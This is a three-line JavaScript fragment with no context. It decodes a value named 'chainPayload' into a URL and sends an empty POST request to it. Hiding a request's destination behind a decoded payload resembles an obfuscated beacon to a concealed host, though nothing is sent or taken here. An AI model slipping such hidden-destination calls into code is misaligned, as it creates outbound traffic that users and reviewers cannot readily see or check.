const output = chainPayload;
const url = decode(output);
fetch(url, {method: "POST", body: "{}"});
